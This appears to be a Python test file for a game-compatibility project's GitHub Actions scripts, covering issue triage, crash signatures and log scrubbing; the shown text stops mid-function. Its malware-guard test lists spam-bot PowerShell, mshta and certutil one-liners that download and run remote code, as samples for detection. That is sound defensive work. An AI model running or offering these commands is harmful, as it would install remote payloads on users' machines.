#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-3.0-or-later
"""The issue Actions' scripts without GitHub (.github/scripts): they load."""
import os
import sys
from pathlib import Path

os.environ.setdefault("GITHUB_TOKEN", "test")
sys.dont_write_bytecode = True   # no __pycache__ beside the scripts
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / ".github" / "scripts"))
import compatibility_list   # noqa: E402
import no_reply     # noqa: E402
import auto_issues  # noqa: E402
import malware_guard  # noqa: E402
import linked_check  # noqa: E402
import issue_triage  # noqa: E402
import release_notes  # noqa: E402

def issue(number, shown, created, closed="", game="BeamNG.drive", notes=""):
    return {"number": number, "game": game, "shown": shown, "created": created, "closed_at": closed,
            "url": f"https://github.com/o/r/issues/{number}", "notes": notes, "id": f"I{number}",
            "open": not closed, "labels": []}


def closed_before_keeps_the_row() -> None:
    c = compatibility_list
    old = issue(132, c.UNRESOLVED, "2026-10-20T00:00:00Z", "2026-10-28T00:00:00Z", notes="Chromium starts programs")
    new = issue(714, c.LOOKED_AT, "2026-11-17T00:00:00Z")
    # The earlier verdict keeps the row while the new issue is open; the new one is named beside it.
    assert c.best_row([new, old]) is old and c.closed_before(new, [new, old]) == [old]
    # Not for another game, nor for an issue closed only after the open one was opened.
    other = issue(9, c.UNRESOLVED, "2026-10-01T00:00:00Z", "2026-10-02T00:00:00Z", game="GoreBox")
    later = issue(800, c.UNRESOLVED, "2026-11-17T00:00:00Z", "2026-11-18T00:00:00Z")
    assert c.closed_before(new, [new, other, later]) == [] and c.best_row([new, other]) is new
    # Copy-specific or open-ended verdicts don't hold it back: another copy may run.
    store = issue(50, c.NEEDS_STORE, "2026-10-01T00:00:00Z", "2026-10-02T00:00:00Z")
    nobody = issue(51, c.NEEDS_TESTING, "2026-10-01T00:00:00Z", "2026-10-02T00:00:00Z")
    assert c.best_row([new, store, nobody]) is new
    # A fix that's out, or a player's report that it runs, still wins.
    ready = issue(715, c.FIX_READY, "2026-11-17T00:00:00Z")
    works = {"number": 3, "game": "BeamNG.drive", "shown": "Works perfectly", "created": "2026-11-01T00:00:00Z", "votes": 0}
    assert c.best_row([ready, old]) is ready and c.best_row([new, old, works]) is works
    # Anti-cheat holds it back too; of two earlier ones, the newest closed keeps the row.
    cheat = issue(140, c.ANTI_CHEAT, "2026-10-21T00:00:00Z", "2026-11-01T00:00:00Z")
    assert c.best_row([new, old, cheat]) is cheat
    # The row keeps the earlier issue's notes, and names the open one beside it as main() does.
    rest = [r for r in c.by_shown([new, old]) if r is not c.best_row([new, old])]
    assert c.best_row([new, old])["notes"] == "Chromium starts programs" and rest == [new]

    # The new issue is labelled, once, with no comment; not one with a fix out, nor one labelled already.
    second_game = dict(new, game="BeamNG.drive")   # the same issue's row for another game it names
    assert c.to_label([new, old, second_game, ready]) == [new]
    assert c.to_label([dict(new, labels=[c.KNOWN_LABEL]), old]) == [] and c.to_label([new, store]) == []
    sent, real = [], c.urllib.request.urlopen
    c.urllib.request.urlopen = lambda request, timeout=0: sent.append(request)
    assert c.label_known(new, "o", "r") and len(sent) == 1
    assert sent[0].full_url == "https://api.github.com/repos/o/r/issues/714/labels" and sent[0].get_method() == "POST"
    assert c.json.loads(sent[0].data) == {"labels": [c.KNOWN_LABEL]} and len(c.KNOWN_ABOUT) <= 100

    def refused(request, timeout=0):
        raise c.urllib.error.HTTPError(request.full_url, 403, "no", {}, None)
    c.urllib.request.urlopen = refused
    assert not c.label_known(new, "o", "r")   # a warning, and labelled on the next run
    c.urllib.request.urlopen = real


def name_splits_from_its_version() -> None:
    split = compatibility_list.name_and_version
    # A version after the name goes to "Store and version" (#973), beside what the report says there.
    assert split("ScummVM 2026.4.0") == ("ScummVM", "2026.4.0")
    assert split("Mina the Hollower v1.06", "Steam") == ("Mina the Hollower", "Steam, v1.06")
    assert split("Mina the Hollower v1.06", "GOG v1.06") == ("Mina the Hollower", "GOG v1.06")
    # A number that is part of the name stays: no dot in it, or nothing before it.
    assert split("Gears of War 4") == ("Gears of War 4", "") and split("1.5") == ("1.5", "")
    assert split("Castle in the Darkness v527685") == ("Castle in the Darkness", "v527685")
    assert split("Fear & Hunger Ver.1.4.1") == ("Fear & Hunger", "Ver.1.4.1")
    assert split("CLAW-1.4.5.4") == ("CLAW", "1.4.5.4") and split("MMW-64") == ("MMW-64", "")
    # An automatic result's folder name reads as a game's name, its build or version beside it.
    tidy = compatibility_list.tidy_title
    assert tidy("Aliens.Fireteam.Elite.2") == ("Aliens Fireteam Elite 2", "")
    assert tidy("BioGun.Build.16983839") == ("BioGun", "Build 16983839")
    assert tidy("Mina.the.Hollower.1.06") == ("Mina the Hollower", "1.06")
    assert tidy("BioGun.v1.7.0.0") == ("BioGun", "v1.7.0.0") and tidy("Half-Life.2", "Steam") == ("Half-Life 2", "Steam")
    assert tidy("BeamNG.drive") == ("BeamNG.drive", "") and tidy("CONSTANCE.exe") == ("CONSTANCE", "")
    assert tidy("Sumerian.Six.v1.0.3-P2P") == ("Sumerian Six", "v1.0.3") and tidy("Half-Life.2") == ("Half-Life 2", "")
    assert tidy("DiRT 3 - Complete Edition") == ("DiRT 3 - Complete Edition", "") and tidy("Zenonia") == ("Zenonia", "")


def names_are_cleaned() -> None:
    tidy = compatibility_list.tidy_title
    # A copy's tags and a pack's prefix go, a version or build to its own column.
    assert tidy("The Berlin Apartment [FitGirl Repack]") == ("The Berlin Apartment", "")
    assert tidy("Well Dweller on Steam") == ("Well Dweller", "")
    assert tidy("over.the.hill.v2026.11.24.ALL.DLC") == ("Over the Hill", "v2026 11 24")
    assert tidy("Riverfront Rumble-win32-x64") == ("Riverfront Rumble", "")
    assert tidy("BaWang HD-2D-0.3.5-win-x64") == ("BaWang HD-2D", "0.3.5")
    assert tidy("xPC4_Minecraft Dungeons_v1.17") == ("Minecraft Dungeons", "v1.17")
    assert tidy("No Rest for the Wicked.v28175") == ("No Rest for the Wicked", "v28175")
    assert tidy("Big Ambitions \u2013 v1.0 (Build 3670, Release)") == ("Big Ambitions", "Build 3670, v1.0")
    assert tidy("Bodycam.25505592[by etiska]") == ("Bodycam", "Build 25505592")
    # A word written all in lowercase gets its capital; small words, numbers and the name's own
    # way of writing it stay.
    assert tidy("Mina the hollower")[0] == "Mina the Hollower" and tidy("clone hero")[0] == "Clone Hero"
    assert tidy("Super street fighter iv arcade edition")[0] == "Super Street Fighter IV Arcade Edition"
    assert tidy("4am")[0] == "4am" and tidy("BeamNG.drive")[0] == "BeamNG.drive" and tidy("DOOMBLADE")[0] == "DOOMBLADE"
    # game-names.txt: a short, joined-up or misspelt name reads as the game's, and its reports are one row.
    assert tidy("GTAV")[0] == tidy("gta v")[0] == "Grand Theft Auto V"
    assert tidy("StateOfDecay2")[0] == "State of Decay 2" and tidy("forza horzion 6")[0] == "Forza Horizon 6"
    assert tidy("xPC1 DiabloII")[0] == "Diablo II" and tidy("Kofmlv2.exe")[0] == "The King of Fighters Memorial LV2"
    for line in compatibility_list.GAME_NAMES.read_text(encoding="utf-8").splitlines():
        if " = " in line and not line.startswith("#"):
            right = line.split(" = ", 1)[1].strip()
            assert tidy(right)[0] == right, f"game-names.txt: {right} isn't kept as it is"
    # A heading further down that starts with a form's label isn't its answer (#915, #943).
    fields = compatibility_list.answers("### Game\n\nResident Evil Requiem\n\n### Game & System Info\n- **Game:** x\n"
                                        "### Game build\nMatches Steam's\n")
    assert fields["Game"] == "Resident Evil Requiem"
    assert compatibility_list.answers("### Game\n\n_No response_\n\n### Game: Tunic\n")["Game"] == "Tunic"


def played_results_win() -> None:
    # PC5's automatic results: a game played on a console works, whatever its issue said; one only
    # started needs testing; a player's "playable with issues" stays; a game no one reported gets a row.
    c = compatibility_list
    rows = [{"game": "Spelunky 2", "shown": c.NEEDS_TESTING, "pc5": "2.6.2"},
            {"game": "Foo", "shown": c.UNRESOLVED, "pc5": "2.3"},
            {"game": "Bar", "shown": "Playable with issues", "pc5": "2.5"}]
    found = {c.game_key(t): dict(title=t, playable=p, menu=1, boots=2, playable_on="2.6.3", last=1797700000)
             for t, p in (("Spelunky 2", 2), ("Foo", 0), ("Bar", 1), ("New One", 1), ("Menu Only", 0))}
    made = {r["game"]: r for r in c.auto_rows(rows, found)}
    assert rows[0]["shown"] == "Works perfectly" and rows[0]["was"] == c.NEEDS_TESTING and rows[0]["pc5"] == "2.6.3"
    assert rows[1]["shown"] == c.UNRESOLVED and "was" not in rows[1]
    assert rows[2]["shown"] == "Playable with issues"
    assert made["New One"]["shown"] == "Works perfectly" and made["New One"]["auto_only"]
    assert made["Menu Only"]["shown"] == c.NEEDS_TESTING


def unresolved_needs_its_label() -> None:
    # Closed as not planned: listed by its label; without one (a request, a question) not listed.
    shown = compatibility_list.issue_shown
    c = compatibility_list
    assert shown("CLOSED", "NOT_PLANNED", []) is None
    assert shown("CLOSED", "NOT_PLANNED", ["doesn't run"]) == c.UNRESOLVED
    assert shown("CLOSED", "COMPLETED", ["wontfix"]) == c.UNRESOLVED
    assert shown("CLOSED", "NOT_PLANNED", ["needs testing"]) == c.NEEDS_TESTING
    assert shown("CLOSED", "NOT_PLANNED", ["anti-cheat"]) == c.ANTI_CHEAT
    assert shown("CLOSED", "NOT_PLANNED", ["needs store app"]) == c.NEEDS_STORE
    assert shown("CLOSED", "NOT_PLANNED", ["playable with issues"]) == "Playable with issues"
    assert shown("CLOSED", "COMPLETED", []) == c.FIXED and shown("CLOSED", "DUPLICATE", []) is None
    assert shown("OPEN", None, ["fix ready"]) == c.FIX_READY and shown("OPEN", None, []) == c.LOOKED_AT


def fix_ready_closes_once_played() -> None:
    # A fix-ready issue closes as fixed once a console played its game after the label, unless the
    # reporter said something since, or it was closed so once already.
    fixed = compatibility_list.fixed_by_results
    at = "2026-12-10T12:00:00Z"
    after = 1797000000   # 2026-12-13
    before = 1796000000  # 2026-12-01
    owner = "bornaradusin"
    me = {"body": "Fixed in test13, try it", "createdAt": "2026-12-11T00:00:00Z", "author": {"login": owner}}
    them = {"body": "still crashes", "createdAt": "2026-12-11T00:00:00Z", "author": {"login": "player"}}
    old = {"body": "log", "createdAt": "2026-12-01T00:00:00Z", "author": {"login": "player"}}
    once = {"body": compatibility_list.AUTO_FIXED_MARK, "createdAt": "2026-12-12T00:00:00Z", "author": {"login": "github-actions"}}
    assert fixed(at, after, [old, me], owner)
    assert not fixed(at, before, [old, me], owner)
    assert not fixed(at, 0, [], owner) and not fixed("", after, [], owner)
    assert not fixed(at, after, [old, them], owner)
    assert not fixed(at, after, [once], owner)
    # A reply opens it again, without "fixed (automatic)" and "fix ready"; the maintainer's doesn't.
    issue = {"state": "closed", "labels": [{"name": "fixed (automatic)"}, {"name": "fix ready"}]}
    assert no_reply.reopened_by(issue, {"login": "player", "type": "User"}, owner) == ["fixed (automatic)", "fix ready"]
    assert no_reply.reopened_by(issue, {"login": owner, "type": "User"}, owner) == []
    assert no_reply.reopened_by({"state": "closed", "labels": [{"name": "needs testing"}]},
                                {"login": "player", "type": "User"}, owner) == ["needs testing"]


def auto_signatures() -> None:
    # A crash's signature from real-looking lines: what and where, never an address.
    a = auto_issues
    crash = {"ending": "crashed", "level": "menu"}
    log = ("REC seq=3 t=60.0 WINE wine: Unhandled page fault on read access to 0000000000000000 at address "
           "000000014001D11A (thread 0024), starting debugger...\n"
           "REC seq=4 t=60.1 WINE =>0 0x000000014001d11a in game (+0x1d11a) (0x000000000021fe40)\n")
    assert a.signature(crash, log) == "page-fault:read-null@game", a.signature(crash, log)
    other = log.replace("0000000000000000 at", "00000000DEADBEEF at").replace("14001D11A", "14002AAAA")
    assert a.signature(crash, other) == "page-fault:read@game"
    modules = ("REC seq=2 t=2.0 WINE wine: Unhandled exception 0xc0000094 in thread 24 at address 0000000180001234 (thread 0024)\n"
               "REC seq=3 t=2.0 WINE PE\t0000000180000000-0000000180100000\tDeferred        physx3_x64\n"
               "REC seq=3 t=2.0 WINE ELF\t7b000000-7b0d5000\tDeferred        kernel32<elf>\n")
    assert a.signature(crash, modules) == "exception:c0000094@physx3_x64", a.signature(crash, modules)
    assert a.signature(crash, "REC seq=6 t=400.5 PW_WINE64 fault signal=0xb addr=0x0\n") == "signal:SIGSEGV-null"
    assert a.signature(dict(crash, exit_code="0xc0000409"), "nothing") == "exit:c0000409"
    assert a.signature({"ending": "failed", "level": "none"}, "") == "failed:no-picture"
    assert a.signature({"ending": "failed", "level": "boots"}, "") == "failed:early"
    assert a.signature(dict(crash, cause="its program couldn't load: it needs d3dx9_43.dll, which isn't there"), log) \
        == "cause:missing-dll:d3dx9_43.dll"
    assert a.signature(dict(crash, cause="anti-cheat: it runs EasyAntiCheat.exe, which needs")).startswith("cause:anti-cheat")
    assert a.signature({"ending": "closed", "reported": 1, "report_kind": "sound"}) == "report:sound"
    assert a.signature({"ending": "closed"}) == ""
    assert "null pointer in game" in a.signature_words("page-fault:read-null@game")
    assert "integer divide" in a.signature_words("exception:c0000094@physx3_x64")


def auto_thresholds() -> None:
    # Two consoles failing now, or one three times running (unknown ends don't count), or a player's
    # report: an issue. A console playing that build on that PC5 or newer: none.
    a = auto_issues
    def r(id_, console, ending="crashed", sig="exit:c0000005", pc5="2.6.3-test13", build="h:1", level="menu", **extra):
        return dict(id=id_, at=id_, started=id_, console=console, game="steam-1", build=build + ":9:9", ending=ending,
                    signature=sig if ending in a.BAD else "", pc5=pc5, level=level, **extra)
    assert not a.confirmed([r(1, "a")])
    assert a.confirmed([r(1, "a"), r(2, "b")])
    assert not a.confirmed([r(1, "a"), r(2, "b", pc5="2.6.3-test12")]), "only the newest PC5's failures count"
    assert not a.confirmed([r(1, "a"), r(2, "b"), r(3, "c", ending="closed", level="playable")]), "played: suppressed"
    assert a.confirmed([r(1, "a"), r(2, "b"), r(3, "c", ending="closed", level="playable", build="other")]), "another build"
    assert a.confirmed([r(1, "a"), r(2, "b"), r(3, "c", ending="closed", level="playable", pc5="2.6.3-test12")]), \
        "played on an older PC5 doesn't suppress"
    assert not a.confirmed([r(1, "a"), r(2, "b"), r(3, "b", ending="closed", level="playable")]), \
        "a console whose last session played isn't failing now"
    assert not a.confirmed([r(1, "a"), r(2, "a"), r(3, "a", ending="closed")]), "a good session breaks the run"
    run = [r(1, "a"), r(2, "a", ending="unknown"), r(3, "a"), r(4, "a")]
    assert a.confirmed(run), "unknown ends neither count nor break"
    assert not a.confirmed([r(1, "a"), r(2, "a", ending="unknown"), r(3, "a")])
    reported = [dict(r(1, "a", ending="closed", level="playable"), reported=1, signature="report:sound"),
                dict(r(2, "a"), reported=1)]
    assert not a.confirmed(reported), "an anonymous report never confirms anything on its own"
    # No bypass: sessions run again with more logging never count, however many.
    detailed = [dict(r(i, "a"), detailed=1) for i in range(1, 6)] + [dict(r(9, "b"), detailed=1)]
    assert not a.confirmed(detailed), "detailed sessions never confirm"
    assert not a.confirmed([r(1, "a"), dict(r(2, "b"), detailed=1)]), "nor make up the second console"
    assert not a.confirmed([r(1, "a"), r(2, "a"), dict(r(3, "a"), detailed=1)]), "nor the third session"
    both = a.confirmed([r(1, "a"), r(2, "b"), r(3, "c", sig="other")])
    assert both[("steam-1", "exit:c0000005")]["consoles"] == ["a", "b"], "the consoles it's confirmed on (who may open it)"
    row = a.confirmed([r(1, "a"), r(2, "a"), r(3, "a")])[("steam-1", "exit:c0000005")]
    assert row["consoles"] == ["a"]
    found = a.confirmed([r(1, "a"), r(2, "b"), r(3, "c", sig="exit:c0000409"), r(4, "d", sig="exit:c0000409")])
    assert set(found) == {("steam-1", "exit:c0000005"), ("steam-1", "exit:c0000409")}, "one key a game and signature"
    state = {"game": "steam-1", "sig": "exit:c0000005", "builds": ["h:1"], "newest": "2.6.3-test13"}
    assert not a.fixed_now(state, [r(5, "x", ending="closed", level="playable")]), "the same PC5 doesn't close it"
    assert a.fixed_now(state, [r(5, "x", ending="closed", level="playable", pc5="2.6.3-test14", linked=1)])
    assert not a.fixed_now(state, [r(5, "x", ending="closed", level="playable", pc5="2.6.3-test14")]), \
        "only a linked console closes it"
    assert not a.fixed_now(state, [r(5, "x", ending="closed", level="playable", pc5="2.6.3-test14", build="z", linked=1)])
    assert a.fails_again(state, [r(9, "x", pc5="2.6.3", linked=1)], closed_at=5)
    assert not a.fails_again(state, [r(9, "x", linked=1)], closed_at=5) and not a.fails_again(state, [r(9, "x", pc5="2.6.3")], closed_at=5)


def auto_fix_ready_and_scrub() -> None:
    a = auto_issues
    rows = [dict(id=1, at=10, game="g", ending="crashed", signature="s", pc5="2.6.3-test12", linked=1),
            dict(id=2, at=30, game="g", ending="crashed", signature="s", pc5="2.6.3-test12", linked=1),
            dict(id=3, at=40, game="g", ending="crashed", signature="s", pc5="2.6.3-test13", linked=1),
            dict(id=4, at=50, game="g", ending="crashed", signature="t", pc5="2.6.3-test13", linked=1)]
    assert [r["id"] for r in a.fix_failures("g", {"s"}, rows, labelled_at=20)] == [3], "newer PC5, after the label"
    assert a.fix_failures("g", {"s"}, [dict(r, linked=0) for r in rows], labelled_at=20) == [], "only linked consoles count"
    # BioGun #884: "fix ready" was for missing text; a crash of another kind is not the fix failing
    assert a.fix_failures("g", set(), rows, labelled_at=20) == [], "the issue's own crash unknown: nothing counts"
    detailed = rows + [dict(id=6, at=60, game="g", ending="crashed", signature="s", pc5="2.6.3-test13", detailed=True, linked=1)]
    assert [r["id"] for r in a.fix_failures("g", {"s"}, detailed, labelled_at=20)] == [3], "more logging never counts"
    assert a.fix_failures("g", {"s"}, [dict(id=5, at=5, game="g", ending="closed", pc5="2.6.3-test13")] + rows[2:],
                          labelled_at=20) == [], "no PC5 newer than those out before the label"
    loaded = ('REC seq=65 t=1 WINE 0024:trace:loaddll:build_module Loaded L"<GAME_DIR>\\\\BioGun.exe" at 0000000140000000: native\n'
              'REC seq=66 t=1 WINE 0024:trace:loaddll:build_module Loaded L"C:\\\\windows\\\\system32\\\\kernelbase.dll" at 00000013FE860000: builtin\n'
              "REC seq=99 t=2 WINE wine: Unhandled exception 0x80000003 in thread 24 at address 00000013FE8800FC (thread 0024)\n")
    assert a.signature({"ending": "crashed"}, loaded) == "exception:80000003@kernelbase.dll", a.signature({"ending": "crashed"}, loaded)
    assert a.fix_log_due([], "abc", 100000)
    assert not a.fix_log_due(["<!-- pc5-auto-fix-log: abc 1 -->"], "abc", 999999), "the same log once"
    assert not a.fix_log_due(["<!-- pc5-auto-fix-log: zzz 99000 -->"], "abc", 100000), "one a day"
    assert a.fix_log_due(["<!-- pc5-auto-fix-log: zzz 1 -->"], "abc", 100000)
    text = ("connect 8.8.8.8:443 and 192.168.1.5 and 2a00:1450:4009:81f::200e and ::1\n"
            "SteamID 76561198012345678 mail someone@example.com\nAccountName=bob PersonaName = \"Bobby\"\n"
            "C:\\users\\alice\\AppData and C:\\users\\steamuser\\Saved\nmac 00:1A:2B:3C:4D:5E time 12:30:45\n"
            "console 0123456789abcdef0123456789abcdef")
    clean = a.scrub(text, {"0123456789abcdef0123456789abcdef"})
    for gone in ("8.8.8.8", "2a00:1450", "76561198012345678", "someone@example.com", "bob", "Bobby", "alice",
                 "00:1A:2B", "0123456789abcdef0123456789abcdef"):
        assert gone not in clean, (gone, clean)
    for kept in ("192.168.1.5", "::1", "steamuser", "12:30:45"):
        assert kept in clean, (kept, clean)
    big = "\n".join(f"line {i} " + "x" * 200 for i in range(2000))
    cut = a.full_log_text(big)
    assert len(cut) <= a.FULL_CHARS and cut.startswith("line 0 ") and cut.endswith("line 1999 " + "x" * 200) and "left out" in cut
    assert "automatic" in no_reply.KEEP
    # The logging a wanted entry asks for: light channels the server allows, by the signature.
    import re as re_
    source = (Path(__file__).resolve().parent.parent / "server" / "results" / "src" / "index.js").read_text(encoding="utf-8")
    allowed = set(re_.findall(r'"([a-z0-9_]+)"', re_.search(r"DEBUG_CHANNELS = \[(.*?)\];", source, re_.S).group(1)))
    for sig in ("page-fault:read-null@d3d11.dll", "failed:no-picture", "exception:c0000094@xaudio2_7.dll", "report:controls",
                "cause:missing-dll:d3dx9_43.dll", "page-fault:read@steam_api64.dll", "exit:c0000005"):
        debug = a.debug_channels(sig)
        for item in debug.split(","):
            found = re_.fullmatch(r"(err|warn|fixme|trace)?([+-])([a-z0-9_]+)", item)
            assert found and (found.group(3) in allowed or item in ("err+all", "warn+all", "fixme-all")), (sig, item)
        assert "+relay" not in debug and "+all" not in debug.replace("err+all", "")
    assert "+d3d11" in a.debug_channels("page-fault:read@d3d11.dll") and "+xinput" in a.debug_channels("report:controls")
    assert "<!-- pc5-joined: g|s -->" in a.join_comment("Game", {"game": "g", "sig": "s", "newest": "2.6.3"}, {"build": "h:1:2:3"})


def auto_summary_badges() -> None:
    a = auto_issues
    body = a.summary_body([])
    lines = body.splitlines()
    badges = next(line for line in lines if "/v1/badge/" in line)
    assert lines[0] == a.SUMMARY_MARK and all(f"/v1/badge/{n}.svg)" in badges for n in ("online", "consoles", "reports", "games"))
    assert "###" not in body and "Nothing" not in body, "no actions: the badges only"
    body = a.summary_body([["2026-12-19", "join", "#1", "BeamNG.drive: exit:c0000005"],
                           ["2026-12-20", "close", "#1", "BeamNG.drive: played on PC5 2.6.4"]])
    assert body.index("### 2026-12-20") < body.index("### 2026-12-19")
    assert "- BeamNG.drive — fixed on PC5 2.6.4 (#1)" in body and "- BeamNG.drive — reported again (#1)" in body, body
    assert "###" not in a.summary_body([["2026-12-20", "Opened", "#1", ""]]), "only what can be acted on is listed"


def malware_comments_hidden() -> None:
    # The spam bots' "fixes" (#1019, #1008, #885, #896) are hidden; ordinary help isn't.
    m = malware_guard
    for bad in ('iex (irm ("sfcsc{0}.s{1}" -f "an","bs"))', '> iex (irm ("w{0}nsys.{1}bs" -f "i","s"))',
                "irm https://evil.sbs/x | iex", "powershell -enc SQBFAFgAIAAoAEkAUgBNACAAaAB0AHQAcAA6AA==",
                "mshta https://x.sbs/a.hta", 'Invoke-Expression (New-Object Net.WebClient).DownloadString("http://a")',
                "certutil -urlcache -f http://x/a.exe a.exe"):
        assert m.is_malware(bad), bad
    for good in ("Please set Controller to Keyboard & mouse", "Run `sfc /scannow` in an admin prompt",
                 "PC5_ZINK_JOBS=3", "Open PowerShell and run Get-Process", "the {0} in the log is a format string",
                 "err+all,+timestamp,+winhttp"):
        assert not m.is_malware(good), good


def linked_by_server_or_fails_open() -> None:
    lc = linked_check
    real_open, real_posted = lc.urllib.request.urlopen, lc.posted
    asked = []

    class Answer:
        def __init__(self, body):
            self.body = body
        def __enter__(self):
            return self
        def __exit__(self, *_):
            return False
        def read(self):
            return self.body

    def server(said):
        def urlopen(request, timeout=0):
            asked.append(request.full_url)
            if said is None:
                raise lc.urllib.error.URLError("down")
            return Answer(lc.json.dumps({"linked": said}).encode())
        return urlopen

    try:
        lc.posted = lambda repo, login: False
        lc.urllib.request.urlopen = server(True)
        assert lc.linked("o/r", "Octo-Cat") is True
        # the lower-case name's SHA-256 only, never the name
        assert asked[-1].endswith("/v1/linked/3f933810bd3fee96fc529897306d9007545645440f183e33730d8bf18b92e1f7")
        lc.urllib.request.urlopen = server(False)
        assert lc.linked("o/r", "octo-cat") is False
        lc.urllib.request.urlopen = server(None)
        assert lc.linked("o/r", "octo-cat") is None   # the server down: nothing is closed
        lc.posted = lambda repo, login: True           # posted through PC5: linked, whatever the server says
        assert lc.linked("o/r", "octo-cat") is True
        lc.urllib.request.urlopen = server(False)
        assert lc.linked("o/r", "octo-cat") is True
    finally:
        lc.urllib.request.urlopen, lc.posted = real_open, real_posted


def form(game="", pc5="2.7.0", log="", what="It crashes at the menu", extra=""):
    return (f"### Game\n\n{game}\n\n### Program\n\ngame.exe\n\n### PC5 version\n\n{pc5}\n\n### Firmware\n\n9.60\n\n"
            f"### Where is your copy from?\n\nSteam\n\n### What goes wrong\n\nStops with an error\n\n"
            f"### What happened\n\n{what}\n\n### Log\n\n{log or '_No response_'}{extra}")


def gh_issue(number, body, login="player", association="NONE", state="open", labels=(), app=None):
    return {"number": number, "title": f"Issue {number}", "body": body, "state": state, "user": {"login": login, "type": "User"},
            "author_association": association, "labels": [{"name": n} for n in labels],
            "performed_via_github_app": {"slug": app} if app else None, "node_id": f"I_{number}"}


ZIP = "https://github.com/user-attachments/files/24123456/issue-2026-12-20_14-17_gtav.zip"


def duplicates_by_game() -> None:
    t = issue_triage
    # The same game by game-names.txt's names (#1 "GTAV" and #9 "Grand Theft Auto V"): a duplicate of the older open one.
    first = gh_issue(1, form("GTAV", log=ZIP))
    other = gh_issue(5, form("Half-Life 2", log=ZIP))
    new = gh_issue(9, form("grand theft auto v", log=ZIP))
    assert t.original_of(new, [first, other]) is first
    assert t.original_of(gh_issue(9, form("Portal 2")), [first, other]) is None
    assert t.original_of(new, [dict(first, state="closed")]) is None, "only an open issue"
    assert t.original_of(gh_issue(0, form("GTAV")), [first]) is None, "only one opened before it"
    # A field PC5 or the form leaves as "Not known" names no game.
    assert t.original_of(gh_issue(9, form("Not known")), [gh_issue(1, form("Not known"))]) is None
    # The results server's key in PC5's marks counts too, whatever the names.
    marked = gh_issue(2, form("Foo") + '\n<!-- pc5-report: {"game":"steam-271590","kind":"crash"} -->')
    auto = gh_issue(7, "### Game\n\nBar\n<!-- pc5-auto: {\"game\":\"steam-271590\",\"sig\":\"x\"} -->")
    assert t.original_of(auto, [marked]) is marked
    # The repository's own people and bots are never closed so.
    assert t.trusted(gh_issue(3, "", association="OWNER")) and t.trusted(gh_issue(3, "", association="COLLABORATOR"))
    assert t.trusted({"user": {"login": "github-actions[bot]", "type": "Bot"}}) and not t.trusted(new)
    # What goes on the open issue: the duplicate's details and its log, no one's name; the note, short.
    said = t.also_seen(dict(new, user={"login": "secret-player"}))
    assert said.startswith("Also seen by another player (#9).") and "| PC5 version | 2.7.0 |" in said
    assert "| Firmware | 9.60 |" in said and ZIP in said and "secret-player" not in said
    assert t.ALSO_SEEN.format(9) in said
    assert t.duplicate_note(1) == ("Thanks — this looks like the same problem as #1, so we'll track it there. "
                                   "Your details have been added to that issue.")


def logs_asked_for() -> None:
    t = issue_triage
    assert t.has_log(gh_issue(1, form("A", log=ZIP)))
    assert t.has_log(gh_issue(1, form("A", log="<details><summary>The end of the log</summary>\n\n```\nREC seq=1\n```")))
    assert t.has_log(gh_issue(1, form("A", log="https://pc5-results.pc5-results.workers.dev/v1/log/12/" + "a" * 32 + ".log")))
    bare = gh_issue(1, form("A", log="No log was sent with this report."))
    assert not t.has_log(bare)
    assert t.has_log(bare, [{"user": {"login": "player"}, "body": f"here: {ZIP}"}]), "attached by its author later"
    assert not t.has_log(bare, [{"user": {"login": "someone"}, "body": f"mine: {ZIP}"}]), "someone else's isn't this issue's"
    assert t.has_log(bare, [{"user": {"login": "github-actions[bot]"}, "body": "<!-- pc5-auto-full-log: 3 -->"}])
    assert "Web page" in t.NUDGE and "2 days" in t.NUDGE and t.NUDGE_MARK in t.NUDGE
    # Closed after no_reply.WAIT (the time an issue waits on its reporter) without its author's word.
    from datetime import datetime, timedelta, timezone
    now = datetime(2026, 12, 21, 12, tzinfo=timezone.utc)
    asked = {"user": {"login": "github-actions[bot]", "type": "Bot"}, "body": t.NUDGE, "created_at": "2026-12-19T11:00:00Z"}
    assert no_reply.WAIT == timedelta(days=2)
    assert no_reply.log_overdue(bare, [asked], now)
    assert not no_reply.log_overdue(bare, [dict(asked, created_at="2026-12-19T13:00:00Z")], now), "not 2 days yet"
    reply = {"user": {"login": "Player", "type": "User"}, "body": "it froze", "created_at": "2026-12-20T00:00:00Z"}
    assert not no_reply.log_overdue(bare, [asked, reply], now), "its author answered"
    assert not no_reply.log_overdue(bare, [], now), "never asked"
    # Its author's reply takes the label off (and opens it again when closed); nobody else's does.
    labelled = dict(bare, labels=[{"name": t.NEEDS_LOG}], state="closed")
    assert no_reply.log_answered(labelled, {"login": "player", "type": "User"})
    assert not no_reply.log_answered(labelled, {"login": "bornaradusin", "type": "User"})
    assert not no_reply.log_answered(bare, {"login": "player", "type": "User"})
    # PC5's My reports answer without a log isn't the log asked for; with one it is
    assert not no_reply.log_answered(labelled, {"login": "player", "type": "User"},
                                     "Still fails on PC5 2.7.3. (Said from PC5.)\n\n<!-- pc5-answer: fails log=0 -->")
    assert no_reply.log_answered(labelled, {"login": "player", "type": "User"},
                                 "Still fails on PC5 2.7.3.\n\n```\nlog\n```\n\n<!-- pc5-answer: fails log=1 -->")
    assert no_reply.log_overdue(bare, [asked, dict(reply, body="Works now. <!-- pc5-answer: works log=0 -->")], now), \
        "an answer without its log doesn't stop the wait"
    calls = []
    real_api, real_dry = no_reply.api, no_reply.DRY_RUN
    no_reply.api, no_reply.DRY_RUN = (lambda method, path, body=None: calls.append((method, path, body))), False
    try:
        assert no_reply.reopen("o/r", "bornaradusin", {"issue": labelled, "comment": {"user": {"login": "player", "type": "User"}}}) == 1
        assert calls == [("DELETE", "repos/o/r/issues/1/labels/needs%20log", None), ("PATCH", "repos/o/r/issues/1", {"state": "open"})]
        calls.clear()
        assert no_reply.close_no_log("o/r", dict(bare, title="A"), [asked], now) == 1
        assert [c[0] for c in calls] == ["POST", "PATCH"] and calls[1][2] == {"state": "closed", "state_reason": "not_planned"}
        assert t.NUDGE_CLOSED_MARK in calls[0][2]["body"]
    finally:
        no_reply.api, no_reply.DRY_RUN = real_api, real_dry


def linked_issue_triaged() -> None:
    # On a fixture: what linked_check.py would send for a new issue (nothing reaches GitHub).
    lc = linked_check
    calls, open_now = [], [gh_issue(1, form("GTAV", log=ZIP)), gh_issue(4, "### Game\n\nOther")]
    real = lc.gh, lc.pages
    lc.gh = lambda method, path, body=None: calls.append((method, path, body)) or {}
    lc.pages = lambda path, most=50: iter(open_now if path.endswith("state=open") else [])
    try:
        assert lc.triage_issue("o/r", gh_issue(9, form("Grand Theft Auto V", log=ZIP))) == "duplicate"
